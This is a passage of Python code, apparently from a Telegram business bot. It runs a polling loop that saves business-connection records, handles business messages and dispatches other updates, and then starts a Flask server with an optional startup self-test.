            data = r.json() if r.status_code == 200 else {}
            if not data.get("ok"):
                print(f"getUpdates not ok: {data}")
                time.sleep(3)
                continue
            for upd in data.get("result", []):
                offset = upd["update_id"] + 1
                if "business_connection" in upd:
                    bc = upd["business_connection"]
                    conn_id = bc.get("id")
                    conns = load_business_connections()
                    conns[conn_id] = {
                        "user_id": (bc.get("user") or {}).get("id"),
                        "is_enabled": bc.get("is_enabled", True),
                        "updated_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S")
                    }
                    save_business_connections(conns)
                    print(f"Saved business_connection: {conn_id} | enabled={bc.get('is_enabled')}")
                elif "business_message" in upd:
                    bmsg = upd["business_message"]
                    try:
                        outcome = process_business_message_event(bmsg, deliver=True)
                        print(f"Business message outcome: {outcome}")
                    except Exception as send_err:
                        print(f"Failed to process/send business reply: {send_err}")
                else:
                    try:
                        bot.process_new_updates([telebot.types.Update.de_json(upd)])
                    except Exception as u_err:
                        print(f"Update dispatch error: {u_err}")
        except Exception as exc:
            print(f"Unified loop error: {exc}")
            time.sleep(4)


threading.Thread(target=unified_updates_loop, daemon=True).start()

if __name__ == "__main__":
    if os.environ.get("RUN_STARTUP_TEST", "1").strip().lower() in {"1", "true", "yes", "on"}:
        run_business_machine_test()
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 5000)))
